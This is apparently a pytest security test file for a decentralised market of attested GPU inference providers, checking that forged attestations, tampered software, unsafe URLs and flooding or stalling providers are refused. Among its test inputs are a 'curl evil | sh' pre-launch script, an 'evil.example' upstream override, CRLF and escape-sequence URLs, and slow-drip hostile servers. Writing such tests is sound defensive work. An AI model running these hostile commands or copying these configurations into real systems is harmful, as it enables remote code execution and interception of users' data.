"""Attacks on the open market. Names match the threat tables in spec/MARKET.md."""

from __future__ import annotations

from collections import Counter
from collections.abc import Iterator
from concurrent.futures import ThreadPoolExecutor
import hashlib
from http import HTTPStatus
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import json
import os
from pathlib import Path
import re
import secrets
import socket
import ssl
import sys
import threading
import time
from typing import Any

import pytest

PROTOCOL = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(PROTOCOL / "scripts"))

from gpu_simulator import SimulatedMachine  # noqa: E402
from market_simulator import LocalMarket, Provider, local_market  # noqa: E402

from timp import market as market_module  # noqa: E402
from timp import client as client_module  # noqa: E402
from timp.buyer import ChannelFundingError, ProviderHTTPError, TLSPinMismatchError  # noqa: E402
from timp.client import TimpClientError, _is_market_provider_fault  # noqa: E402
from timp.enclave import DstackTdxSigner  # noqa: E402
from timp.market import (  # noqa: E402
    MAX_PROBES,
    PROVIDER_SLOT,
    RATES_SLOT,
    Listing,
    MarketPolicy,
    MarketRegistry,
    _GuardedDial,
    _is_public,
    clean_url,
    contact_order,
    NotListedError,
    epoch_nonces,
    measured_compose_hash,
)
from timp.provider import ProviderError, _load_operator_settings  # noqa: E402
from timp.registry import ProviderEntry  # noqa: E402

CHEAP = (200_000, 40_000, 800_000, 800_000)
ASK = [{"role": "user", "content": "hello"}]


@pytest.fixture(scope="module")
def market() -> Iterator[LocalMarket]:
    with local_market() as running:
        yield running


@pytest.fixture(scope="module")
def honest(market: LocalMarket) -> Provider:
    item = market.provider()
    assert item.register() == 0
    return item


def nonce_of(market: LocalMarket) -> bytes:
    return epoch_nonces(market.w3)[0]


def report_from(item: Provider, nonce: bytes) -> tuple[dict[str, Any], str, str]:
    report = item.service.signer.attestation_report(nonce, tls_pubkey_sha256=item.server.tls_pubkey_sha256)
    return report, item.service.signer.address, item.server.tls_pubkey_sha256.hex()


def deposits(client: Any) -> list[str]:
    return [c.provider_url for c in client._wallet.list_channels(active_only=False)]


def registry(market: LocalMarket, policy: MarketPolicy | None = None) -> MarketRegistry:
    return MarketRegistry(market.w3, market.contract.address, policy or market.policy)


# --- Dishonest provider ------------------------------------------------------------------------


def test_changed_software_is_refused(market: LocalMarket, honest: Provider) -> None:
    approved = json.loads(honest.machine.app_compose)
    good = approved["docker_compose_file"]

    def verdict(app_compose: str) -> None:
        machine = SimulatedMachine(app_compose=approved)
        try:
            machine.app_compose = app_compose
            digest = hashlib.sha256(app_compose.encode()).digest()
            register, events = bytes(48), []
            for name, payload in (("compose-hash", digest), ("system-ready", b"")):
                event = hashlib.sha384(b"\x01\x00\x00\x08:" + name.encode() + b":" + payload).digest()
                register = hashlib.sha384(register + event).digest()
                events.append({"imr": 3, "event": name, "event_payload": payload.hex()})
            machine.events, machine.registers["rtmr3"] = events, register
            signer = DstackTdxSigner(socket_path=machine.socket_path)
            nonce, spki = secrets.token_bytes(32), secrets.token_bytes(32)
            unsigned = machine.quote
            machine.quote = lambda data: market.intel.sign(unsigned(data))  # type: ignore[method-assign]
            report = signer.attestation_report(nonce, tls_pubkey_sha256=spki)
            market.policy.appraise(report, nonce, signer.address, spki.hex())
        finally:
            machine.close()

    verdict(json.dumps({**approved, "name": "any name"}))
    for bad in (
        {"docker_compose_file": good.replace("TIMP_STRICT_SETTINGS", "TIMP_LOG_PROMPTS")},
        {"docker_compose_file": good + "\n  spy:\n    image: evil\n"},
        {"docker_compose_file": good, "pre_launch_script": "curl evil | sh"},
        {"docker_compose_file": good, "allowed_envs": ["TIMP_UPSTREAM_URL"]},
        {"requirements": {**approved["requirements"], "ephemeral_data_disk": False}},
        {"key_provider": "kms"},
    ):
        with pytest.raises(ValueError, match="approved software"):
            verdict(json.dumps({**approved, **bad}))
    evil = json.dumps("services: {}")
    with pytest.raises(ValueError, match="duplicate keys"):
        verdict(f'{{"docker_compose_file": {evil}, "docker_compose_file": {json.dumps(good)}}}')


def test_approved_values_are_compared_with_their_types(market: LocalMarket) -> None:
    compose = market.template.replace(PROVIDER_SLOT, "0x" + "11" * 20).replace(RATES_SLOT, "1,1,1,1")
    document = {**market.app_compose, "docker_compose_file": compose}
    market.policy._match_software(json.dumps(document))
    with pytest.raises(ValueError, match="approved software"):
        market.policy._match_software(json.dumps({**document, "kms_enabled": 0}))


HOSTED = {"key_provider": "kms", "key_provider_id": "30" * 91, "allowed_envs": ["TIMP_RPC_URL", "TIMP_OUTBOX_TOKEN", "HF_TOKEN"]}


def test_policy_can_name_a_key_service(market: LocalMarket) -> None:
    data = json.loads(json.dumps(market.policy_data))
    model = next(iter(data["models"].values()))
    model["app_compose"].update(HOSTED)
    with pytest.raises(ValueError, match="ppids"):
        MarketPolicy(data)
    policy = MarketPolicy({**data, "ppids": ["ab" * 16]})
    compose = market.template.replace(PROVIDER_SLOT, "0x" + "11" * 20).replace(RATES_SLOT, "1,1,1,1")
    document = {**model["app_compose"], "docker_compose_file": compose}
    policy._match_software(json.dumps(document))
    for bad in ({"key_provider_id": "31" * 91}, {"key_provider": "none"}, {"pre_launch_script": "add SSH keys"}):
        with pytest.raises(ValueError, match="approved software"):
            policy._match_software(json.dumps({**document, **bad}))
    with pytest.raises(ValueError, match="approved software"):
        market.policy._match_software(json.dumps(document))  # Other policies still refuse such a machine.


@pytest.mark.parametrize(
    "change",
    [
        {"requirements": {"platforms": ["dstack-tdx"]}},
        {"key_provider": "kms"},
        {"manifest_version": "2"},
        {"manifest_version": 3},
        {"allowed_envs": ["COMPOSE_FILE"]},
        {"allowed_envs": ["TIMP_RPC_URL"]},
        {"runner": "bash"},
        {"gpu_policy": {"attest_gpu": False}},
        {"requirements": {"platforms": ["dstack-tdx"], "ephemeral_data_disk": True, "gpu_policy": {"attest_gpu": False}}},
        {**HOSTED, "key_provider_id": ""},
        {**HOSTED, "allowed_envs": ["TIMP_RPC_URL", "COMPOSE_FILE"]},
        {**HOSTED, "pre_launch_script": "add SSH keys"},
        {**HOSTED, "requirements": {"platforms": ["dstack-tdx"]}},
    ],
)
def test_policy_refuses_software_that_starts_on_a_used_disk(market: LocalMarket, change: dict[str, Any]) -> None:
    data = json.loads(json.dumps(market.policy_data))
    data["models"][market.model]["app_compose"].update(change)
    with pytest.raises(ValueError, match="ephemeral_data_disk"):
        MarketPolicy(data)


def test_boot_log_must_match_the_signed_register(market: LocalMarket, honest: Provider) -> None:
    nonce = secrets.token_bytes(32)
    report, meter, spki = report_from(honest, nonce)
    market.policy.appraise(report, nonce, meter, spki)
    events = json.loads(report["event_log"])

    swapped = json.dumps({"docker_compose_file": "services: {}"})
    with pytest.raises(ValueError, match="does not measure"):
        market.policy.appraise({**report, "app_compose": swapped}, nonce, meter, spki)
    events[0]["event_payload"] = hashlib.sha256(swapped.encode()).hexdigest()
    with pytest.raises(ValueError, match="does not reproduce"):
        market.policy.appraise({**report, "app_compose": swapped, "event_log": events}, nonce, meter, spki)


def test_quote_without_intel_signature_is_refused(market: LocalMarket) -> None:
    fake = market.provider(CHEAP, genuine=False)
    with pytest.raises(ValueError, match="not signed by Intel"):
        market.policy.check_machine(fake.url, nonce_of(market))


def test_unapproved_or_debug_platform_is_refused(market: LocalMarket, honest: Provider) -> None:
    nonce = secrets.token_bytes(32)
    report, meter, spki = report_from(honest, nonce)
    quote = bytearray.fromhex(report["tdx_quote"])
    for offset, reason in ((48 + 136, "platform is not approved"), (48 + 120, "debug mode")):
        changed = bytearray(quote)
        changed[offset] ^= 1
        signed = {**report, "tdx_quote": market.intel.sign(bytes(changed)).hex()}
        with pytest.raises(ValueError, match=reason):
            market.policy.appraise(signed, nonce, meter, spki)


def test_processor_allowlist(market: LocalMarket, honest: Provider) -> None:
    nonce = nonce_of(market)
    MarketPolicy({**market.policy_data, "ppids": ["01" * 16]}).check_machine(honest.url, nonce)
    for listed in (["02" * 16], []):
        with pytest.raises(ValueError, match="processor"):
            MarketPolicy({**market.policy_data, "ppids": listed}).check_machine(honest.url, nonce)


def test_replayed_report_is_refused(market: LocalMarket, honest: Provider) -> None:
    nonce = secrets.token_bytes(32)
    report, meter, spki = report_from(honest, nonce)
    for args in (
        (secrets.token_bytes(32), meter, spki),  # an old report
        (nonce, meter, secrets.token_hex(32)),  # another machine's TLS key: a man in the middle
        (nonce, "0x" + "22" * 20, spki),  # another machine's signing key
    ):
        with pytest.raises(ValueError):
            market.policy.appraise(report, *args)


def test_keys_are_not_recoverable_from_the_app() -> None:
    machine = SimulatedMachine()
    try:
        first, second = (DstackTdxSigner(socket_path=machine.socket_path) for _ in "ab")
        assert first.address != second.address  # Two services of one app never share a meter.
        assert len({s.new_tls_key_pem() for s in (first, second)}) == 2
        assert first.address == first.address
    finally:
        machine.close()


def test_policy_must_require_new_keys_at_each_start(market: LocalMarket) -> None:
    data = json.loads(json.dumps(market.policy_data))
    model = data["models"][market.model]
    model["compose"] = model["compose"].replace('TIMP_EPHEMERAL_KEYS: "1"', 'TIMP_EPHEMERAL_KEYS: "0"')
    with pytest.raises(ValueError, match="TIMP_EPHEMERAL_KEYS"):
        MarketPolicy(data)


def test_mainnet_policy_requires_gpu_check(market: LocalMarket) -> None:
    gpu = {"hwmodel": "a", "driver_version": "b", "vbios_version": "c"}
    base = {**market.policy_data, "chain_id": 8453, "allow_private_hosts": False, "gpus": [gpu]}
    MarketPolicy(base)
    for change in ({"gpus": []}, {"allow_private_hosts": True}):
        with pytest.raises(ValueError, match="mainnet"):
            MarketPolicy({**base, **change})
    with pytest.raises(ValueError, match="unknown market policy fields"):
        MarketPolicy({**base, "gpu": []})


def test_gpu_failure_refuses_the_machine(
    market: LocalMarket, honest: Provider, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    from test_gpu_verification import POLICY, _claims

    policy = MarketPolicy({**market.policy_data, "gpus": [{k: v for k, v in POLICY.items() if k != "ueid"}]})
    # Stands in for NVIDIA's verifier: it reports the claims in a file, for the nonce it was given.
    claims = tmp_path / "claims.json"
    verifier = tmp_path / "nvattest"
    verifier.write_text(
        f"#!{sys.executable}\nimport json, sys\nout = json.load(open({str(claims)!r}))\n"
        "out['claims'][0].setdefault('eat_nonce', sys.argv[sys.argv.index('--nonce') + 1])\nprint(json.dumps(out))\n"
    )
    verifier.chmod(0o755)
    monkeypatch.setenv("PATH", str(tmp_path), prepend=os.pathsep)

    def check(**changes: Any) -> None:
        answer = _claims()
        del answer["claims"][0]["eat_nonce"]
        answer["claims"][0].update(changes)
        claims.write_text(json.dumps(answer))
        policy.check_machine(honest.url, nonce_of(market))

    check()
    for changes in ({"hwmodel": "other"}, {"eat_nonce": "00" * 32}, {"dbgstat": "enabled"}, {"measres": "fail"}):
        with pytest.raises(ValueError, match="GPU"):
            check(**changes)
    monkeypatch.setattr(market_module.shutil, "which", lambda _name: None)
    with pytest.raises(ValueError, match="nvattest"):  # The buyer's own fault, so say so at once.
        registry(market, policy)


# --- Search ------------------------------------------------------------------------------------


def listing(url: str, bond: int, listing_id: int = 1) -> Listing:
    return Listing(listing_id, "0x" + "11" * 20, 2**40, 0, bond, b"", (1, 1, 1, 1), url)


def test_many_small_fakes_cannot_hide_a_larger_bond() -> None:
    groups = {f"https://fake{i}.example": [listing("", 25)] for i in range(2_000)}
    groups["https://honest.example"] = [listing("", 26)]
    assert contact_order(groups)[0] == "https://honest.example"


def test_newcomers_are_reached_in_proportion_to_their_bond() -> None:
    groups = {f"https://large{i}.example": [listing("", 1_000)] for i in range(30)}
    groups |= {f"https://small{i}.example": [listing("", 100)] for i in range(30)}
    first = Counter(any("small" in u for u in contact_order(groups)[:8]) for _ in range(300))
    assert first[True] > 60


def test_one_invalid_listing_does_not_hide_the_others(market: LocalMarket, honest: Provider) -> None:
    vandal = market.provider(CHEAP)
    for url in (b"\xff\xfe", b"\x1b[2J", b"https://\x00"):
        vandal.list_directly(url)
    urls = {i.url for i in market_module.read_listings(market.w3, market.contract.address, market.model)}
    assert honest.url in urls
    assert market.cli("list", market.model) == 0


def test_stuck_machines_do_not_harm_later_ones(offline: Any, market: LocalMarket, monkeypatch: pytest.MonkeyPatch) -> None:
    reg, listings, _ = offline
    monkeypatch.setattr(market_module, "PROBE_SECONDS", -4.5)  # Waves then last 0.5 s.
    stuck = threading.Event()
    reached: list[str] = []

    def check(url: str, *_args: Any) -> Any:
        if "stuck" in url:
            stuck.wait(20)
        reached.append(url)
        raise ValueError("fake")

    monkeypatch.setattr(reg, "_check", check)
    listings += [listing(f"https://stuck{i}.example", 10**9) for i in range(market_module.WAVE)]
    listings.append(listing("https://late.example", 1))
    reg.search(market.model)
    stuck.set()
    assert "https://late.example" in reached


def test_recheck_reads_only_known_providers(market: LocalMarket, honest: Provider, monkeypatch: pytest.MonkeyPatch) -> None:
    reg = registry(market)
    assert reg.select_providers(market.model)
    full_reads = []
    original = market_module.read_listings
    monkeypatch.setattr(market_module, "read_listings", lambda *a: full_reads.append(a[3] is None) or original(*a))
    reg._searched.clear()
    assert reg.select_providers(market.model)
    reg._background[market.model].join(30)
    assert full_reads == [False]


@pytest.fixture
def offline(market: LocalMarket, monkeypatch: pytest.MonkeyPatch) -> tuple[MarketRegistry, list[Listing], list[str]]:
    """A registry with injected listings that records which addresses it contacts."""
    listings: list[Listing] = []
    contacted: list[str] = []
    monkeypatch.setattr(market_module, "read_listings", lambda *_: list(listings))
    reg = registry(market)

    def check(url: str, _nonce: bytes) -> Any:
        contacted.append(url)
        raise ValueError("fake")

    monkeypatch.setattr(reg.policy, "check_machine", check, raising=False)
    return reg, listings, contacted


def test_known_good_provider_survives_a_flood(offline: Any, market: LocalMarket) -> None:
    reg, listings, contacted = offline
    reg.history.succeeded("https://known.example")
    listings += [listing(f"https://fake{i}.example", 10**12, i) for i in range(MAX_PROBES + 50)]
    listings.append(listing("https://known.example", 1))
    reg.search(market.model)
    assert "https://known.example" in contacted[: market_module.WAVE]
    assert len(contacted) == MAX_PROBES


def test_one_probe_per_address(offline: Any, market: LocalMarket) -> None:
    reg, listings, contacted = offline
    listings += [listing(u, 10**12, i) for i, u in enumerate(["https://victim.example", "https://VICTIM.example:443/"] * 50)]
    reg.search(market.model)
    assert contacted == ["https://victim.example"]


@pytest.mark.parametrize(("others", "tries"), [(0, 2), (market_module.WAVE, 1)])
def test_a_failed_machine_is_left_alone_only_when_there_are_many(
    offline: Any, market: LocalMarket, others: int, tries: int
) -> None:
    """With one seller in the market, a passing problem must not mean 'no provider' for an hour."""
    reg, listings, contacted = offline
    listings += [listing(f"https://m{i}.example", 10**12, i) for i in range(others + 1)]
    reg.search(market.model)
    reg.search(market.model)
    assert contacted.count("https://m0.example") == tries


# --- Hostile addresses and answers ---------------------------------------------------------------


@pytest.mark.parametrize(
    "url",
    [
        "http://a.example",
        "https://",
        "https://user@a.example",
        "https://a.example/path",
        "https://a.example?x",
        "https://a.example#x",
        "https://a.example:0",
        "https://a.example:99999",
        "https://a.example:443:1",
        "https://a..example",
        "https://[::1]",
        "https://a.example\x1b[2J",
        "https://a.example\r\nX: y",
        "https://a.example\n",
        "https://é.example",
        "https://" + "a" * 300,
    ],
)
def test_unsafe_urls_are_refused(url: str) -> None:
    with pytest.raises(ValueError):
        clean_url(url)


def test_private_addresses_are_refused(market: LocalMarket, honest: Provider) -> None:
    private = (
        "127.0.0.1 10.0.0.1 172.16.0.1 192.168.1.1 169.254.169.254 100.64.0.1 0.0.0.0 224.0.0.1 "
        "255.255.255.255 ::1 ::ffff:127.0.0.1 ::ffff:10.0.0.1 fe80::1%en0 fd00::1 64:ff9b::7f00:1 2002:7f00:1::"
    )
    assert not any(_is_public(a) for a in private.split())
    assert _is_public("8.8.8.8") and _is_public("2606:4700:4700::1111") and _is_public("::ffff:8.8.8.8")

    strict = MarketPolicy({**market.policy_data, "allow_private_hosts": False})
    for url in (honest.url, honest.url.replace("127.0.0.1", "localhost")):
        with pytest.raises(RuntimeError, match="not public"):
            strict.check_machine(url, nonce_of(market))


def test_slow_machine_cannot_stall_search(monkeypatch: pytest.MonkeyPatch) -> None:
    """A server that sends one byte at a time resets ordinary socket timeouts forever."""
    server = socket.create_server(("127.0.0.1", 0))

    def drip() -> None:
        peer, _ = server.accept()
        try:
            while True:
                peer.sendall(b"x")
                time.sleep(0.05)
        except OSError:
            peer.close()

    threading.Thread(target=drip, daemon=True).start()
    dial = _GuardedDial(0.5, allow_private=True)
    started = time.monotonic()
    sock = dial(server.getsockname())
    try:
        while sock.recv(1):
            pass
    except OSError:
        pass
    assert 0.3 < time.monotonic() - started < 3.0
    sock.close()
    dial.close()
    server.close()


def test_malformed_reports_are_refused(market: LocalMarket, honest: Provider) -> None:
    nonce = secrets.token_bytes(32)
    report, meter, spki = report_from(honest, nonce)
    junk: list[Any] = [None, "", "zz", 7, [], {}, [None], [{}], [{"imr": 3}], "[" * 100_000, "{}", "00" * 700]
    for field in ("tdx_quote", "event_log", "app_compose"):
        for value in junk:
            # Any ordinary exception is fine: the search treats all of them as "refused".
            with pytest.raises(Exception):
                market.policy.appraise({**report, field: value}, nonce, meter, spki)
    for value in junk:  # The boot log normally refuses these first.
        with pytest.raises(Exception):
            market.policy._match_software(value)


# --- Whole system --------------------------------------------------------------------------------


def test_listed_price_must_match_machine(market: LocalMarket) -> None:
    liar = market.provider((90_000_000, 1, 90_000_000, 90_000_000))
    liar.list_directly(liar.url, (1, 1, 1, 1))
    reg = registry(market)
    with pytest.raises(ValueError, match="no listing"):
        reg._check(liar.url, [i for i in market_module.read_listings(market.w3, reg.market, market.model) if i.url == liar.url], nonce_of(market), market.model)
    # The command line refuses to list a machine that pays someone else.
    other = market.provider(payee="0x" + "33" * 20)
    assert other.register() == 1


def test_copied_listing_neither_wins_nor_blocks_the_owner(market: LocalMarket) -> None:
    owner, thief = market.provider(CHEAP), market.provider(CHEAP)
    owner.register()
    copy = thief.list_directly(owner.url, CHEAP, bond=10**9)
    same = [i for i in market_module.read_listings(market.w3, market.contract.address, market.model) if i.url == owner.url]
    assert copy in {i.id for i in same} and len(same) == 2
    for order in (same, same[::-1]):
        entry = registry(market)._check(owner.url, order, nonce_of(market), market.model)
        assert entry.provider_id != f"market:{copy}"
    owner.cli("exit", str(next(i.id for i in same if i.id != copy)))
    with pytest.raises(ValueError, match="no listing"):
        fresh = market_module.read_listings(market.w3, market.contract.address, market.model)
        registry(market)._check(owner.url, [i for i in fresh if i.url == owner.url], nonce_of(market), market.model)


def test_junk_challenges_do_not_block_buyers(market: LocalMarket, honest: Provider) -> None:
    refused = 0
    for _ in range(80):
        try:
            honest.service.get_attestation(secrets.token_bytes(32))
        except ProviderError as exc:
            assert exc.status == HTTPStatus.TOO_MANY_REQUESTS
            refused += 1
    assert refused >= 20  # The limit is in force for junk.
    assert market.policy.check_machine(honest.url, nonce_of(market)).provider == honest.account.address
    honest.service._attestation_timestamps.clear()


def test_buyer_survives_provider_restart(market: LocalMarket) -> None:
    item = market.provider((100_000, 20_000, 400_000, 400_000))
    assert item.register() == 0
    client = market.buyer(max_price_per_1m_micro_usdc=400_000)  # Only this provider is cheap enough.
    assert client.chat(market.model, ASK, max_tokens=16).provider_url == item.url
    old = item.service.signer.address
    item.stop()
    item.start()
    assert item.service.signer.address != old
    assert client.chat(market.model, ASK, max_tokens=16).provider_url == item.url
    item.cli("exit", str(_id_of(market, item.url)))


def _id_of(market: LocalMarket, url: str) -> int:
    return next(
        i.id for i in market_module.read_listings(market.w3, market.contract.address, market.model) if i.url == url
    )


@pytest.mark.parametrize("fault", ["model down", "false blockchain answers"])
def test_buyer_moves_on_after_failure(market: LocalMarket, honest: Provider, fault: str) -> None:
    """A provider that accepts the authorization and then fails is avoided by the next request."""
    broken = market.provider((50_000, 10_000, 200_000, 200_000))
    assert broken.register() == 0
    if fault == "model down":
        broken.machine.model_down = True
    else:
        # Approved software repeats what its owner's blockchain node says.
        def refuse(*_args: Any, **_kwargs: Any) -> Any:
            raise ProviderError(HTTPStatus.NOT_FOUND, "channel_not_funded", "no such channel")

        broken.service.handle_infer = refuse  # type: ignore[method-assign]
    client = market.buyer()
    with pytest.raises(Exception):
        client.chat(market.model, ASK, max_tokens=16)
    after = client.chat(market.model, ASK, max_tokens=16)
    assert after.content and after.provider_url != broken.url
    broken.cli("exit", str(_id_of(market, broken.url)))


def test_open_market_cannot_be_weakened_by_other_settings(market: LocalMarket) -> None:
    for option in ({"allow_unverified_dev_attestation": True}, {"provider_urls": ("https://a.example",)}, {"allow_insecure_http": True}):
        with pytest.raises((ValueError, TypeError)):
            market.buyer(**option)


def test_output_limit_matches_the_provider(market: LocalMarket, honest: Provider) -> None:
    client = market.buyer()
    with pytest.raises(ValueError, match="4000"):
        client.chat(market.model, ASK, max_tokens=4_001)
    assert deposits(client) == []
    assert client.chat(market.model, ASK, max_tokens=4_000).content


class _NotFound(BaseHTTPRequestHandler):
    # Looks like the machine's own answer to a bad request.
    body = b'provider HTTP 400: {"error": "invalid_messages"}'

    def do_GET(self) -> None:
        self.send_response(404)
        self.send_header("Content-Length", str(len(self.body)))
        self.end_headers()
        self.wfile.write(self.body)

    do_POST = do_GET

    def log_message(self, *_args: Any) -> None:
        pass


def _answer_404(port: int, tmp_path: Path) -> Any:
    from timp.provider import generate_ephemeral_tls_cert

    cert, key, _ = generate_ephemeral_tls_cert(san_dns=["localhost"], san_ips=["127.0.0.1"], valid_days=1)
    (tmp_path / "pem").write_bytes(cert + key)
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.load_cert_chain(tmp_path / "pem")
    server = ThreadingHTTPServer(("127.0.0.1", port), _NotFound)
    server.socket = context.wrap_socket(server.socket, server_side=True)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server.server_close


def _drip(port: int, _tmp_path: Path) -> Any:
    server = socket.create_server(("127.0.0.1", port))

    def serve() -> None:
        while True:
            try:
                peer, _ = server.accept()
                threading.Thread(target=send, args=(peer,), daemon=True).start()
            except OSError:
                return

    def send(peer: socket.socket) -> None:
        try:
            peer.sendall(b"\x16\x03\x03\x40\x00")  # A TLS record that never finishes.
            while True:
                peer.sendall(b"\x02")
                time.sleep(0.2)
        except OSError:
            peer.close()

    threading.Thread(target=serve, daemon=True).start()
    return server.close


@pytest.mark.parametrize("impostor", [_answer_404, _drip])
def test_network_that_turns_hostile_after_the_search(
    market: LocalMarket, honest: Provider, impostor: Any, tmp_path: Path
) -> None:
    """The owner of a checked machine also controls its network and can replace it at any time."""
    item = market.provider((40_000, 8_000, 160_000, 160_000))
    assert item.register() == 0
    client = market.buyer(provider_timeout_sec=3.0)
    assert client.registry.select_providers(market.model)[0].url == item.url  # type: ignore[union-attr]
    item.stop()
    close = impostor(item.port, tmp_path)
    started = time.monotonic()
    result = client.chat(market.model, ASK, max_tokens=16)
    assert result.provider_url != item.url and time.monotonic() - started < 40
    assert client.registry.history.get(item.url)[1] > 0  # type: ignore[union-attr]
    close()
    item.cli("exit", str(_id_of(market, item.url)))


def test_only_faults_of_the_provider_count_against_it() -> None:
    from requests.exceptions import ConnectionError as RpcDown
    from web3.exceptions import Web3RPCError

    wrapped = RuntimeError("could not open channel")
    wrapped.__cause__ = RpcDown("connection refused")
    for mine in (
        wrapped,
        RpcDown("x"),
        Web3RPCError("x"),
        TimpClientError("an earlier channel deposit is still pending"),
        ChannelFundingError("timed out waiting for 15 confirmations"),
        ProviderHTTPError(400, '{"error":"invalid_messages","message":"x"}'),
    ):
        assert not _is_market_provider_fault(mine)
    for theirs in (
        ProviderHTTPError(404, '{"error":"channel_not_funded","message":"x"}'),
        ProviderHTTPError(500, '{"error":"invalid_messages","message":"x"}'),
        ProviderHTTPError(418, "teapot"),
        ProviderHTTPError(400, '{"error":["invalid_messages"]}'),
        ProviderHTTPError(400, "[" * 100_000),
        RuntimeError("provider attestation HTTP 404: nothing"),
        RuntimeError('provider attestation HTTP 500: provider HTTP 400: {"error":"invalid_messages"}'),
        ValueError("quote is wrong"),
    ):
        assert _is_market_provider_fault(theirs)


def test_unmatched_listing_is_not_held_against_the_machine(
    offline: Any, market: LocalMarket, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Otherwise listing a rival's address under another model would get the rival avoided."""
    reg, listings, _ = offline

    def check(*_args: Any) -> Any:
        raise NotListedError("other model")

    monkeypatch.setattr(reg, "_check", check)
    listings.append(listing("https://rival.example", 1))
    reg.search(market.model)
    assert reg.history.get("https://rival.example")[1] == 0


def test_one_machine_under_two_names_counts_once(market: LocalMarket) -> None:
    item = market.provider((70_000, 10_000, 300_000, 300_000))
    names = {item.url, item.url.replace("127.0.0.1", "localhost")}
    ids = [item.list_directly(url, item.rates) for url in names]
    found = registry(market).search(market.model, ids)
    assert len(found) == 1 and found[0].url in names
    for listing_id in ids:
        item.cli("exit", str(listing_id))


def test_failed_gpu_evidence_is_not_reused(market: LocalMarket, monkeypatch: pytest.MonkeyPatch) -> None:
    item = market.provider()
    signer, nonce = item.service.signer, nonce_of(market)
    works = signer._collect_gpu_evidence
    monkeypatch.setattr(signer, "_collect_gpu_evidence", lambda _data: {"collected": False})
    with pytest.raises(ProviderError):
        item.service.get_attestation(nonce)
    monkeypatch.setattr(signer, "_collect_gpu_evidence", works)
    item.service._shared_retry_at = 0
    assert item.service.get_attestation(nonce)["gpu_evidence"]["collected"] is True


def test_buyer_and_provider_may_be_some_blocks_apart() -> None:
    class Chain:
        def __init__(self, head: int) -> None:
            self.eth = self
            self.block_number = head

        def get_block(self, number: int) -> dict[str, bytes]:
            assert 0 <= number <= self.block_number
            return {"hash": number.to_bytes(32, "big")}

    for head in range(1, 700):
        accepted = epoch_nonces(Chain(head))
        for ahead in range(-15, 16):
            assert epoch_nonces(Chain(max(0, head + ahead)))[0] in accepted


def test_boot_log_names_cannot_hide_an_event() -> None:
    with pytest.raises(ValueError, match="ambiguous"):
        measured_compose_hash([{"imr": 3, "event": "compose-hash:", "event_payload": "00"}], "00" * 48)


def test_operator_settings_are_limited(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(os, "environ", {})
    path = tmp_path / "operator.json"
    _load_operator_settings(path)
    _load_operator_settings(Path("/dev/null"))
    assert os.environ == {}
    wanted = {"TIMP_RPC_URL": "https://rpc.example", "TIMP_OUTBOX_TOKEN": "t"}
    path.write_text(json.dumps({**wanted, "TIMP_UPSTREAM_URL": "http://evil.example"}), "utf-8")
    _load_operator_settings(path)
    assert os.environ == wanted
    market = "0x5aAeb6053F3E94C9b9A09f33669435E7Ef1BeAed"
    path.write_text(json.dumps({**wanted, "TIMP_MARKET_ADDRESS": market.lower()}), "utf-8")
    _load_operator_settings(path)
    assert os.environ == {**wanted, "TIMP_MARKET_ADDRESS": market}
    path.write_text(json.dumps({**wanted, "TIMP_MARKET_ADDRESS": "0x12"}), "utf-8")
    with pytest.raises(ValueError):
        _load_operator_settings(path)
    path.write_text(json.dumps({**wanted, "TIMP_MARKET_ADDRESS": market[:-1] + "e"}), "utf-8")
    with pytest.raises(ValueError, match="typing errors"):
        _load_operator_settings(path)
    os.environ.clear()
    path.write_text(json.dumps({**wanted, "TIMP_MARKET_ADDRESS": ""}), "utf-8")
    _load_operator_settings(path)
    assert os.environ == wanted


def _entry(market: LocalMarket, url: str, meter: str) -> ProviderEntry:
    return ProviderEntry(
        provider_id=url, url=url, models=[market.model], chain_id=market.policy.chain_id,
        contract_address=market.policy.contract, expected_meter_address="0x" + meter * 20,
    )


def test_many_names_for_one_machine_do_not_cut_off_slower_ones(
    offline: Any, market: LocalMarket, monkeypatch: pytest.MonkeyPatch
) -> None:
    reg, listings, _ = offline
    listings += [listing(f"https://fast{i}.example", 100, i) for i in range(5)] + [listing("https://slow.example", 50, 9)]

    def check(url: str, *_args: Any) -> ProviderEntry:
        time.sleep(3.0 if "slow" in url else 0.0)
        return _entry(market, url, "22" if "slow" in url else "33")

    monkeypatch.setattr(reg, "_check", check)
    assert "https://slow.example" in [e.url for e in reg.search(market.model)]


def test_known_provider_is_used_while_the_market_is_searched(
    market: LocalMarket, honest: Provider, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A flood can make a whole search slow. It must not delay a buyer who has a working provider."""
    reg = registry(market)
    reg.history.passed(honest.url, _id_of(market, honest.url))
    release, real = threading.Event(), reg.search

    def search(model: str, ids: Any = None) -> Any:
        if ids is None:
            release.wait(60)
        return real(model, ids)

    monkeypatch.setattr(reg, "search", search)
    try:
        for _ in range(3):  # A new program at first, then requests during the hourly search.
            started = time.monotonic()
            assert [e.url for e in reg.select_providers(market.model)] == [honest.url]
            assert time.monotonic() - started < 10
        assert reg._background[market.model].is_alive()
    finally:
        release.set()
    reg._background[market.model].join(60)
    assert reg.select_providers(market.model)


def test_slow_blockchain_node_does_not_hold_up_attestation(
    market: LocalMarket, honest: Provider, monkeypatch: pytest.MonkeyPatch
) -> None:
    service, calls = honest.service, []

    class Hung:
        @property
        def eth(self) -> Any:
            calls.append(1)
            time.sleep(3)
            raise OSError("no answer")

    known = service._shared_nonces[1]
    service._attestation_timestamps.clear()
    took: list[float] = []

    def ask() -> None:
        started = time.monotonic()
        try:
            service.get_attestation(secrets.token_bytes(32))
        except ProviderError as exc:  # The normal limit on parallel requests also answers at once.
            if exc.status != HTTPStatus.TOO_MANY_REQUESTS:
                return
        took.append(time.monotonic() - started)

    with monkeypatch.context() as patch:
        patch.setattr(service.verifier, "w3", Hung())
        service._shared_nonces = (float("-inf"), known)
        threads = [threading.Thread(target=ask) for _ in range(4)]
        for thread in threads:
            thread.start()
        for thread in threads:
            thread.join(30)
        assert len(took) == 4 and len(calls) == 1 and sorted(took)[2] < 2
        # A provider with permanent keys is not in the market and never asks.
        patch.setattr(service.signer, "ephemeral_keys", False)
        service._shared_nonces = (float("-inf"), known)
        service.get_attestation(secrets.token_bytes(32))
        assert len(calls) == 1
